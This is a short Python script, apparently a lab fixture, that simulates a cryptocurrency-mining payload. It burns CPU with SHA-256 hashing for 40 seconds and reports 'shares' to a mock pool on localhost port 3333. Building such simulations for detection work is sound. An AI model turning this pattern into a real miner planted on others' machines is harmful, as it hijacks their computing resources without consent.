"""Attacker payload for the lab: a CPU "miner" that reports shares to a pool.

It hashes for a while and connects to the attacker's pool (127.0.0.1:3333) every
few seconds, like real miners do. Harmless outside the lab: it only burns CPU.
"""

import hashlib
import os
import socket
import time

end = time.time() + 40
nonce = 0
while time.time() < end:
    block = os.urandom(64)
    for _ in range(200_000):
        block = hashlib.sha256(block).digest()
        nonce += 1
    try:
        with socket.create_connection(("127.0.0.1", 3333), timeout=1) as s:
            s.sendall(f"share {nonce} {block.hex()}\n".encode())
    except OSError:
        pass
